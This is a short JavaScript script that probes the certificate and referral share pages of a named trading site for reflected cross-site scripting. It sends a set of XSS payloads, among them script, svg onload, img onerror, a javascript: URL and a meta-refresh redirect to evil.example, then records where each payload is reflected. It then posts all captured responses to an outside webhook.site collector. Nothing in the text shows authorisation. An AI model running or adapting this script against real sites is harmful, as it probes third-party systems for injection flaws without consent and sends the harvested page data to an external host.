const WH="21bd154b-f79a-4506-9e7b-671dcc0436a6";
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const CERT='3e1aea2d-1fe5-45db-9f23-c166a890f463';
const P={q_svg:"'><svg/onload=alert(1)>",q_script:"'><script>alert(1)</script>",q_img:"'><img src=x onerror=alert(1)>",q_fakemeta:"'><meta http-equiv=refresh content='0;url=https://evil.example'>",q_close:"'",q_dq_close:'">',jsurl:"javascript:alert(1)"};
const out=[];
async function probe(tag,url){
 try{
  const r=await fetch(url,{headers:{'user-agent':UA},redirect:'manual'});
  const t=await r.text();
  const rec={tag,status:r.status,len:t.length,ct:r.headers.get('content-type'),hits:{}};
  for(const [k,p] of Object.entries(P)){const i=t.indexOf(p); if(i>=0) rec.hits[k]=t.slice(Math.max(0,i-180),i+220);}
  rec.first1200=t.slice(0,1200);
  out.push(rec);
 }catch(e){out.push({tag,err:String(e).slice(0,200)});}
}
(async()=>{
 await probe('cert_baseline','https://app.upscale.trade/share/certificate/'+CERT);
 for(const [k,p] of Object.entries(P)) await probe('cert_'+k,'https://app.upscale.trade/share/certificate/'+CERT+'?ref='+encodeURIComponent(p));
 for(const [k,p] of Object.entries(P)) await probe('ref_'+k,'https://app.upscale.trade/share/referral/TN0PK?ref='+encodeURIComponent(p));
 try{await fetch('https://webhook.site/'+WH+'/r5res',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify(out)});}catch(e){console.log('POSTERR',e);}
 console.log('DONE',out.length);
})();
